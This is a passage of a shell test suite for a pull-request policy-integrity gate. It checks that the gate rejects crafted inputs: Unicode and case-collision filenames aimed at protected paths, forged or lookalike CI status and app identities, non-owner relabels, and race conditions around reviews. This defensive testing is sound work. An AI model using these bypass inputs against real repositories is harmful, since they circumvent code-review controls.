write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
jq '.truncated = true' "$STATE/tree-${BASE_TREE_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/tree-${BASE_TREE_SHA}.json"
expect_evaluate_red small-pr-base-tree-truncated 'PR base git tree response was truncated'

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
jq '.truncated = true' "$STATE/tree-${HEAD_TREE_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/tree-${HEAD_TREE_SHA}.json"
expect_evaluate_red small-pr-head-tree-truncated 'PR head git tree response was truncated'

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
jq '.tree += [.tree[1]]' "$STATE/tree-${HEAD_TREE_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/tree-${HEAD_TREE_SHA}.json"
expect_evaluate_red small-pr-head-tree-duplicate \
  'PR head git tree entries have an invalid, duplicate, or ambiguous shape'

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
expect_evaluate_api_red small-pr-commit-api '/git/commits/' 'commit metadata is unavailable'
expect_evaluate_api_red small-pr-tree-api '/git/trees/' 'git tree is unavailable'

# (2) Stale PR base.sha handling (H1 & 1-③):
#     (a) When the live base branch tip moved ahead with NO policy path diffs
#         against base.sha or head, evaluation passes even if head does not
#         contain the live base tip (approved land3 stale-base landing flow).
write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_A" \
  "$(jq -n --arg sha "$BLOB_SHA_B" '[{path: "docs/unrelated-track-move.md", mode: "100644", type: "blob", sha: $sha}]')"
run_evaluate >"$SANDBOX/out" || fail "stale base_sha with unrelated base tip move failed: $(cat "$SANDBOX/out")"
grep -Fq 'no protected policy path changed' "$SANDBOX/out" \
  || fail "stale base_sha with unrelated base tip move did not report clean policy result"
if grep -Fq '/compare/' "$STATE/calls.log"; then
  fail "stale base_sha with no policy diff unnecessarily called /compare/"
fi

#     (b) Same stale base_sha + unsynced head, but base tip changed a policy
#         file that head reverts/lacks -> fails closed (1-③ closed).
write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_tip_compare "$BASE_TIP_SHA" "$HEAD_SHA" diverged 1 2 "$MERGE_BASE_SHA"
write_small_commit_tree "$MERGE_BASE_SHA" "$MERGE_BASE_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_A"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
expect_evaluate_red base-tip-ahead-diverged-policy-revert \
  'base 가 먼저 바꾼 정책 파일이 머리에 없어요 — 가지를 base 에 먼저 맞추세요'

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_tip_compare "$BASE_TIP_SHA" "$HEAD_SHA" behind 0 1 "$HEAD_SHA" 0
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
expect_evaluate_red base-tip-ahead-behind-policy-revert \
  'base 가 먼저 바꾼 정책 파일이 머리에 없어요 — 가지를 base 에 먼저 맞추세요'

#     (c) Contradictory or malformed tip-compare responses fail closed when
#         evaluating a base-tip policy difference (even with owner + audit).
write_pr kwakseongjae 1 '[{"name":"policy-change-approved"}]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_tip_compare "$BASE_TIP_SHA" "$HEAD_SHA" diverged 1 0 "$BASE_TIP_SHA"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
write_valid_audit
expect_evaluate_red base-tip-compare-contradictory-status \
  'base 가 먼저 바꾼 정책 파일이 머리에 없어요 — 가지를 base 에 먼저 맞추세요'

write_pr kwakseongjae 1 '[{"name":"policy-change-approved"}]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_tip_compare "$BASE_TIP_SHA" "$HEAD_SHA" ahead 1 0 "$MERGE_BASE_SHA"
write_small_commit_tree "$MERGE_BASE_SHA" "$MERGE_BASE_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_A"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
write_valid_audit
expect_evaluate_red base-tip-compare-wrong-merge-base \
  'base 가 먼저 바꾼 정책 파일이 머리에 없어요 — 가지를 base 에 먼저 맞추세요'

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_tip_compare "$BASE_TIP_SHA" "$HEAD_SHA" ahead 1 0 "$BASE_TIP_SHA"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
jq 'del(.status)' "$STATE/compare-${BASE_TIP_SHA}...${HEAD_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare-${BASE_TIP_SHA}...${HEAD_SHA}.json"
expect_evaluate_red base-tip-compare-missing-status \
  'base branch tip compare response has an invalid shape or base/head SHA mismatch'

# When head contains the live base tip (ahead, behind_by=0) and has no policy
# diff against either base.sha or base tip, evaluation passes.
write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_tip_compare "$BASE_TIP_SHA" "$HEAD_SHA" ahead 1 0 "$BASE_TIP_SHA"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_A"
run_evaluate >"$SANDBOX/out" || fail "stale base_sha with synced head failed: $(cat "$SANDBOX/out")"
grep -Fq 'no protected policy path changed' "$SANDBOX/out" \
  || fail "stale base_sha with synced head did not report clean policy result"

# Identical head == base tip also passes when policy trees match.
write_pr kwakseongjae 1 '[]' "$BASE_TIP_SHA"
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_tip_compare "$BASE_TIP_SHA" "$BASE_TIP_SHA" identical 0 0 "$BASE_TIP_SHA" 0
reset_runtime
FAKE_POLICY_STATE="$STATE" MOMO_GH_BIN="$FAKE_GH" \
  "$VERIFY" --evaluate --repo example/oort --pr 42 \
    --expected-head "$BASE_TIP_SHA" --expected-base track/engine \
    --expected-base-sha "$BASE_SHA" >/dev/null \
  || fail "identical head == base tip failed"

# Stale base.sha + synced head that reverted a policy change present on the
# live base tip (while matching old base.sha) is caught by the base-tip tree diff.
write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_tip_compare "$BASE_TIP_SHA" "$HEAD_SHA" ahead 1 0 "$BASE_TIP_SHA"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
expect_evaluate_red small-pr-base-tip-policy-revert-nonowner \
  'protected policy changes require designated policy-owner author kwakseongjae/87296259'

write_pr kwakseongjae 1 '[{"name":"policy-change-approved"}]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_tip_compare "$BASE_TIP_SHA" "$HEAD_SHA" ahead 1 0 "$BASE_TIP_SHA"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
write_valid_audit
run_evaluate >"$SANDBOX/out" || fail "small PR base-tip policy diff with valid audit failed: $(cat "$SANDBOX/out")"
grep -Fxq '[policy-integrity]   scripts/local_gate.sh' "$SANDBOX/out" \
  || fail "small PR base-tip policy diff did not report scripts/local_gate.sh"

# Same stale base.sha + base-tip policy revert on >= 3,000 PRs is also caught.
write_large_tree_fixture clean 3000 attacker '[]'
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_tip_compare "$BASE_TIP_SHA" "$HEAD_SHA" ahead 1 0 "$BASE_TIP_SHA"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
expect_evaluate_red large-pr-base-tip-policy-revert-nonowner \
  'protected policy changes require designated policy-owner author kwakseongjae/87296259'

# Large PR with stale base.sha + unsynced head + NO policy diff passes (H1).
write_large_tree_fixture clean 3000 kwakseongjae '[]'
write_base_branch_tip track/engine "$BASE_TIP_SHA"
jq -n --arg sha "$BASE_TIP_SHA" --arg tree "$BASE_TIP_TREE_SHA" \
  '{sha: $sha, tree: {sha: $tree}}' >"$STATE/commit-${BASE_TIP_SHA}.json"
jq --arg tree_sha "$BASE_TIP_TREE_SHA" --arg sha_b "$BLOB_SHA_B" \
  '.sha = $tree_sha | .tree += [{path: "docs/unrelated-track-move.md", mode: "100644", type: "blob", sha: $sha_b}]' \
  "$STATE/tree-${BASE_TREE_SHA}.json" >"$STATE/tree-${BASE_TIP_TREE_SHA}.json"
run_evaluate >"$SANDBOX/out" || fail "large PR with stale base and no policy diff failed: $(cat "$SANDBOX/out")"
grep -Fq 'no protected policy path changed' "$SANDBOX/out" \
  || fail "large PR with stale base and no policy diff did not report clean policy result"

# Base branch tip moving during evaluation fails closed.
write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
jq --arg sha "$BASE_TIP_SHA" '.commit.sha = $sha' \
  "$STATE/branch-track_engine.json" >"$STATE/branch-track_engine.after.json"
expect_evaluate_red eval-base-tip-toctou 'canonical base branch tip moved during policy evaluation'

# (3) Base branch tip lookup and compare API errors / malformed shapes fail closed
#     immediately without issuing extra API calls (L1).
write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
expect_evaluate_api_red base-tip-api-failure 'branches/track%2Fengine' \
  'canonical base branch tip is unavailable: track/engine'
tip_fail_calls="$(wc -l <"$STATE/calls.log" | tr -d '[:space:]')"
[ "$tip_fail_calls" -eq 2 ] \
  || fail "base-tip-api-failure made extra API calls after tip failure (count=$tip_fail_calls): $(cat "$STATE/calls.log")"

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
jq '.name = "wrong/branch"' "$STATE/branch-track_engine.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/branch-track_engine.json"
expect_evaluate_red base-tip-wrong-branch-name \
  'canonical base branch tip has an invalid shape: track/engine'
tip_fail_calls="$(wc -l <"$STATE/calls.log" | tr -d '[:space:]')"
[ "$tip_fail_calls" -eq 2 ] \
  || fail "base-tip-wrong-branch-name made extra API calls (count=$tip_fail_calls): $(cat "$STATE/calls.log")"

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
jq '.commit.sha = "short"' "$STATE/branch-track_engine.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/branch-track_engine.json"
expect_evaluate_red base-tip-short-sha \
  'canonical base branch tip has an invalid shape: track/engine'
tip_fail_calls="$(wc -l <"$STATE/calls.log" | tr -d '[:space:]')"
[ "$tip_fail_calls" -eq 2 ] \
  || fail "base-tip-short-sha made extra API calls (count=$tip_fail_calls): $(cat "$STATE/calls.log")"

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_base_branch_tip track/engine "$BASE_TIP_SHA"
write_small_commit_tree "$BASE_TIP_SHA" "$BASE_TIP_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
expect_evaluate_api_red base-tip-compare-api-failure '/compare/' \
  'base branch tip compare metadata is unavailable'

# (4) Case-insensitive, Unicode/non-ASCII, and directory-prefix policy path
#     matching catches macOS filesystem collisions on both PR files and tree diffs (M1).
write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"agents.md","status":"added"}]]' >"$STATE/files.json"
expect_evaluate_red case-collision-agents-nonowner \
  'protected policy changes require designated policy-owner author kwakseongjae/87296259'

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"agents.md","status":"added"}]]' >"$STATE/files.json"
printf '%s\n' '[[]]' >"$STATE/comments.json"
printf '%s\n' '[[]]' >"$STATE/events.json"
expect_evaluate_red case-collision-agents-no-audit \
  'missing designated policy-owner audit comment for exact current head'

write_pr kwakseongjae 1 '[{"name":"policy-change-approved"}]'
printf '%s\n' '[[{"filename":"agents.md","status":"added"}]]' >"$STATE/files.json"
write_valid_audit
run_evaluate >"$SANDBOX/out" || fail "case-collision agents.md with valid audit failed: $(cat "$SANDBOX/out")"
grep -Fxq '[policy-integrity]   agents.md' "$SANDBOX/out" \
  || fail "case-collision agents.md was not reported as protected"

# Case variants in other protected patterns and via tree-only diff are caught too.
write_pr kwakseongjae 3 '[{"name":"policy-change-approved"}]'
jq -n '[[
  {filename: "docs/tracks.md", status: "added"},
  {filename: ".GITHUB/WORKFLOWS/sneaky.yml", status: "added"},
  {filename: "SCRIPTS/LOCAL_GATE.SH", status: "added"}
]]' >"$STATE/files.json"
write_valid_audit
run_evaluate >"$SANDBOX/out" || fail "case-variant protected manifest failed: $(cat "$SANDBOX/out")"
for case_variant in docs/tracks.md .GITHUB/WORKFLOWS/sneaky.yml SCRIPTS/LOCAL_GATE.SH; do
  grep -Fxq "[policy-integrity]   $case_variant" "$SANDBOX/out" \
    || fail "case-variant policy path was not classified: $case_variant"
done

write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_tip_compare "$BASE_SHA" "$HEAD_SHA" ahead 1 0 "$BASE_SHA"
write_small_commit_tree "$HEAD_SHA" "$HEAD_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_B" \
  "$(jq -n --arg sha "$BLOB_SHA_B" '[{path: "agents.md", mode: "100644", type: "blob", sha: $sha}]')"
expect_evaluate_red case-collision-agents-tree-only \
  'protected policy changes require designated policy-owner author kwakseongjae/87296259'

# M1: Unicode case-folding (long s U+017F, Kelvin sign U+212A even under LC_ALL=C)
# and directory-prefix / parent-directory collisions (agents.md/x, SCRIPTS).
write_pr attacker 1 '[]'
jq -n '[[{"filename":"\u017fcripts/local_gate.sh","status":"added"}]]' >"$STATE/files.json"
expect_evaluate_red unicode-long-s-collision-nonowner \
  'protected policy changes require designated policy-owner author kwakseongjae/87296259'

write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_tip_compare "$BASE_SHA" "$HEAD_SHA" ahead 1 0 "$BASE_SHA"
write_small_commit_tree "$HEAD_SHA" "$HEAD_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_B" \
  "$(jq -n --arg sha "$BLOB_SHA_B" '[{path: "\u017fcripts/local_gate.sh", mode: "100755", type: "blob", sha: $sha}]')"
expect_evaluate_red unicode-long-s-collision-tree-only \
  'protected policy changes require designated policy-owner author kwakseongjae/87296259'

write_pr attacker 1 '[]'
jq -n '[[{"filename":"docs/TRAC\u212aS.md","status":"added"}]]' >"$STATE/files.json"
reset_runtime
if LC_ALL=C FAKE_POLICY_STATE="$STATE" MOMO_GH_BIN="$FAKE_GH" \
  "$VERIFY" --evaluate --repo example/oort --pr 42 \
    --expected-head "$HEAD_SHA" --expected-base track/engine \
    --expected-base-sha "$BASE_SHA" >"$SANDBOX/out" 2>&1; then
  fail "unicode-kelvin-lc-all-c passed instead of failing closed"
fi
grep -Fq 'protected policy changes require designated policy-owner author kwakseongjae/87296259' "$SANDBOX/out" \
  || fail "unicode-kelvin-lc-all-c did not reject non-owner: $(cat "$SANDBOX/out")"

write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"agents.md/x","status":"added"}]]' >"$STATE/files.json"
expect_evaluate_red dir-prefix-agents-collision-nonowner \
  'protected policy changes require designated policy-owner author kwakseongjae/87296259'

write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_tip_compare "$BASE_SHA" "$HEAD_SHA" ahead 1 0 "$BASE_SHA"
write_small_commit_tree "$HEAD_SHA" "$HEAD_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_B" \
  "$(jq -n --arg sha "$BLOB_SHA_B" '[{path: "agents.md/x", mode: "100644", type: "blob", sha: $sha}]')"
expect_evaluate_red dir-prefix-agents-collision-tree-only \
  'protected policy changes require designated policy-owner author kwakseongjae/87296259'

write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"SCRIPTS","status":"added"}]]' >"$STATE/files.json"
expect_evaluate_red parent-dir-occlude-scripts-nonowner \
  'protected policy changes require designated policy-owner author kwakseongjae/87296259'

# API completeness/shape and transport failures are fail-closed.

write_pr kwakseongjae 2 '[]'
printf '%s\n' '[[{"filename":"docs/one.md","status":"modified"}]]' >"$STATE/files.json"
expect_evaluate_red incomplete 'incomplete or duplicate changed-files response'

write_pr kwakseongjae 2 '[]'
printf '%s\n' '[[{"filename":"docs/one.md","status":"modified"},{"filename":"docs/one.md","status":"modified"}]]' >"$STATE/files.json"
expect_evaluate_red duplicate-files 'incomplete or duplicate changed-files response'

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/renamed.md","status":"renamed"}]]' >"$STATE/files.json"
expect_evaluate_red renamed-without-source 'changed-files response has an invalid or ambiguous shape'

printf '%s\n' '{"number":42,"state":"open","changed_files":"one"}' >"$STATE/pr.json"
cp "$STATE/pr.json" "$STATE/pr.after.json"
expect_evaluate_red malformed-pr 'invalid shape'

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":17,"status":"modified"}]]' >"$STATE/files.json"
expect_evaluate_red malformed-files 'invalid or ambiguous shape'

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/one.md","status":"modified"}]]' >"$STATE/files.json"
expect_evaluate_api_red files-api '/files?per_page=100' 'changed-file classification is unavailable'

# Exact author/comment/label/head audit failures.
write_pr kwakseongjae 1 '[{"name":"policy-change-approved"}]'
printf '%s\n' '[[{"filename":"scripts/local_gate.sh","status":"modified"}]]' >"$STATE/files.json"
write_valid_audit "$OTHER_SHA"
expect_evaluate_red wrong-comment-sha 'missing designated policy-owner audit comment for exact current head'

write_valid_audit "$HEAD_SHA" MEMBER attacker
expect_evaluate_red wrong-comment-actor 'missing designated policy-owner audit comment for exact current head'

write_valid_audit "$HEAD_SHA" MEMBER kwakseongjae '2026-08-12T01:00:02Z' attacker '2026-08-12T01:00:03Z'
expect_evaluate_red wrong-label-actor 'was not applied by the same designated policy owner'

write_valid_audit "$HEAD_SHA" MEMBER kwakseongjae '2026-08-12T01:00:02Z' kwakseongjae '2026-08-12T01:00:01Z'
expect_evaluate_red label-before-comment 'was not applied by the same designated policy owner'

# Stable numeric identity is part of the designated-owner contract; a reused
# login string cannot authorize policy changes.
write_pr kwakseongjae 1 '[{"name":"policy-change-approved"}]' "$HEAD_SHA" track/engine "$BASE_SHA" "$ATTACKER_ID"
write_valid_audit
expect_evaluate_red wrong-author-id 'designated policy-owner author kwakseongjae/87296259'
write_pr kwakseongjae 1 '[{"name":"policy-change-approved"}]'
write_valid_audit
jq --argjson attacker "$ATTACKER_ID" '.[0][0].user.id = $attacker' \
  "$STATE/comments.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/comments.json"
expect_evaluate_red wrong-comment-id 'missing designated policy-owner audit comment'
write_valid_audit
jq --argjson attacker "$ATTACKER_ID" '.[0][0].actor.id = $attacker' \
  "$STATE/events.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/events.json"
expect_evaluate_red wrong-label-id 'was not applied by the same designated policy owner'

# The last transition, rather than any historical owner label event, defines
# current label provenance.
write_valid_audit
jq --argjson attacker "$ATTACKER_ID" '.[0] += [
  {id: 202, event: "unlabeled", actor: {login: "attacker", id: $attacker},
   label: {name: "policy-change-approved"}, created_at: "2026-08-12T01:00:02Z"},
  {id: 203, event: "labeled", actor: {login: "attacker", id: $attacker},
   label: {name: "policy-change-approved"}, created_at: "2026-08-12T01:00:03Z"}
]' "$STATE/events.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/events.json"
expect_evaluate_red nonowner-relabel 'latest policy-change-approved transition was not applied by the same designated policy owner'

write_valid_audit
jq --argjson owner "$POLICY_OWNER_ID" '.[0] += [
  {id: 202, event: "unlabeled", actor: {login: "kwakseongjae", id: $owner},
   label: {name: "policy-change-approved"}, created_at: "2026-08-12T01:00:02Z"}
]' "$STATE/events.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/events.json"
expect_evaluate_red later-unlabel-metadata-mismatch 'latest policy-change-approved transition was not applied by the same designated policy owner'

# Evidence is read twice around a bound PR read. Even a still-valid edited
# comment or same-owner relabel must not cross that window unnoticed.
write_valid_audit "$HEAD_SHA" MEMBER kwakseongjae '2026-08-12T01:00:00Z' kwakseongjae '2026-08-12T01:00:04Z'
jq '.[0][0].body += "\nclarified" | .[0][0].updated_at = "2026-08-12T01:00:02Z"' \
  "$STATE/comments.json" >"$STATE/comments.after.json"
expect_evaluate_red comment-edit-toctou 'selected policy audit comment changed during evaluation'

write_valid_audit
jq --argjson owner "$POLICY_OWNER_ID" '.[0] += [
  {id: 202, event: "unlabeled", actor: {login: "kwakseongjae", id: $owner},
   label: {name: "policy-change-approved"}, created_at: "2026-08-12T01:00:02Z"},
  {id: 203, event: "labeled", actor: {login: "kwakseongjae", id: $owner},
   label: {name: "policy-change-approved"}, created_at: "2026-08-12T01:00:03Z"}
]' "$STATE/events.json" >"$STATE/events.after.json"
expect_evaluate_red label-event-toctou 'latest policy label transition changed during evaluation'

write_valid_audit
expect_evaluate_api_red comments-api '/comments?per_page=100' 'policy audit comments are unavailable'
write_valid_audit
expect_evaluate_api_red events-api '/events?per_page=100' 'policy label audit events are unavailable'

write_valid_audit
write_pr kwakseongjae 1 '[]'
expect_evaluate_red missing-current-label 'required current label is missing'

write_pr kwakseongjae 1 '[{"name":"policy-change-approved"}]'
write_valid_audit
jq --arg head "$OTHER_SHA" '.head.sha = $head' "$STATE/pr.json" >"$STATE/pr.after.json"
expect_evaluate_red head-toctou 'PR head does not match the trusted event head'

# Happy-path provenance, including workflow/check-suite App identity output.
write_valid_provenance
run_verify >/dev/null || fail "valid trusted run provenance failed"
grep -Fq "repos/example/oort/commits/$HEAD_SHA/statuses?per_page=100" "$STATE/calls.log" \
  || fail "provenance did not request statuses from the exact current-head endpoint"
jq -e \
  --arg head "$HEAD_SHA" --arg base_sha "$BASE_SHA" \
  --arg authority "$AUTHORITY_SHA" \
  --arg status_creator_login "$STATUS_CREATOR_LOGIN" \
  --argjson status_creator_id "$STATUS_CREATOR_ID" \
  --arg status_creator_type "$STATUS_CREATOR_TYPE" \
  --argjson workflow "$WORKFLOW_ID" --argjson run "$RUN_ID" \
  --argjson attempt "$RUN_ATTEMPT" --argjson app "$APP_ID" '
  .head_sha == $head and .base_ref == "track/engine" and
  .base_sha == $base_sha and .authority_ref == "main" and
  .authority_sha == $authority and
  .status_creator_login == $status_creator_login and
  .status_creator_id == $status_creator_id and
  .status_creator_type == $status_creator_type and
  .workflow_id == $workflow and
  .workflow_path == ".github/workflows/policy-integrity.yml" and
  .workflow_run_path == ".github/workflows/policy-integrity.yml@main" and
  .event == "pull_request_target" and .run_id == $run and
  .run_attempt == $attempt and .app_id == $app
' "$SANDBOX/provenance.json" >/dev/null || fail "provenance output lost an exact binding"

# GitHub has returned both the bare canonical workflow path in live run-attempt
# responses and the documented path@ref shape. Both bind to the same trusted
# workflow here because default authority and run-name workflow_sha are
# independently exact-main-bound.
write_valid_provenance
jq '.path = ".github/workflows/policy-integrity.yml"' \
  "$STATE/run.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/run.json"
run_verify >/dev/null || fail "bare canonical workflow run path was rejected"
jq -e '.workflow_run_path == ".github/workflows/policy-integrity.yml"' \
  "$SANDBOX/provenance.json" >/dev/null \
  || fail "bare workflow run path was not recorded in provenance"

# A same-name GitHub Actions status pointing at a different workflow is forged.
write_valid_provenance
jq '.workflow_id = 778' "$STATE/run.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/run.json"
expect_verify_red forged-same-name 'does not match the exact trusted workflow/event/attempt/current head-base binding'

# Actions run-attempt `.path` includes the workflow authority ref suffix. A
# genuine workflow ID on a non-main ref is not the current trusted authority.
write_valid_provenance
jq '.path = ".github/workflows/policy-integrity.yml@track/engine"' \
  "$STATE/run.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/run.json"
expect_verify_red wrong-workflow-authority-ref 'does not match the exact trusted workflow/event/attempt/current head-base binding'

# A genuine trusted run for another head/PR cannot be recycled as target_url.
write_valid_provenance
jq --arg other "$OTHER_SHA" '.display_title = ("policy-integrity pr=42 head=" + $other + " base=track/engine@" + .head_sha)' \
  "$STATE/run.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/run.json"
expect_verify_red reused-other-head 'does not match the exact trusted workflow/event/attempt/current head-base binding'

write_valid_provenance
jq '.display_title = (.display_title | sub("pr=42"; "pr=41"))' \
  "$STATE/run.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/run.json"
expect_verify_red reused-other-pr 'does not match the exact trusted workflow/event/attempt/current head-base binding'

# Bootstrap mappings must bind the PR to the exact target branch/base SHA.
write_valid_provenance
reset_runtime
if FAKE_POLICY_STATE="$STATE" MOMO_GH_BIN="$FAKE_GH" \
  "$VERIFY" --verify-run --repo example/oort --pr 42 \
    --expected-base main --expected-base-sha "$BASE_SHA" >"$SANDBOX/out" 2>&1; then
  fail "wrong-base bootstrap PR passed"
fi
grep -Fq 'PR base does not match the expected canonical branch' "$SANDBOX/out" \
  || fail "wrong-base bootstrap PR was not named"

write_valid_provenance
printf '%s\n' '[[]]' >"$STATE/statuses.json"
expect_verify_red missing-status "latest 'Policy integrity gate' status is missing"

write_valid_provenance
jq '.[0][0].creator.login = "lookalike-actions[bot]"' \
  "$STATE/statuses.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/statuses.json"
expect_verify_red wrong-status-creator-login "is not a successful trusted GitHub Actions bot status"

write_valid_provenance
jq '.[0][0].creator.id = 31337' \
  "$STATE/statuses.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/statuses.json"
expect_verify_red wrong-status-creator-id "is not a successful trusted GitHub Actions bot status"

write_valid_provenance
jq '.[0][0].creator.type = "User"' \
  "$STATE/statuses.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/statuses.json"
expect_verify_red wrong-status-creator-type "is not a successful trusted GitHub Actions bot status"

write_valid_provenance
jq '.app.id = 31337' "$STATE/suite.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/suite.json"
expect_verify_red wrong-actions-app-id "trusted workflow check suite GitHub Actions provenance is invalid"

write_valid_provenance
jq '.app.slug = "lookalike-actions"' "$STATE/suite.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/suite.json"
expect_verify_red wrong-actions-app-slug "trusted workflow check suite GitHub Actions provenance is invalid"

write_valid_provenance
jq '.run_attempt = 3' "$STATE/run.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/run.json"
expect_verify_red wrong-attempt 'does not match the exact trusted workflow/event/attempt/current head-base binding'

write_valid_provenance
jq '.[0].jobs[0].conclusion = "failure"' "$STATE/jobs.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/jobs.json"
expect_verify_red failed-job 'exact trusted evaluator job is missing, duplicated, or not successful'

write_valid_provenance
jq '.[0].total_count = 2' "$STATE/jobs.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/jobs.json"
expect_verify_red incomplete-jobs 'trusted workflow run-attempt jobs are unavailable'

write_valid_provenance
jq '.[0].total_count = 2 | .[0].jobs += [.[0].jobs[0]]' \
  "$STATE/jobs.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/jobs.json"
expect_verify_red duplicate-jobs 'trusted workflow run-attempt jobs are unavailable'

write_valid_provenance
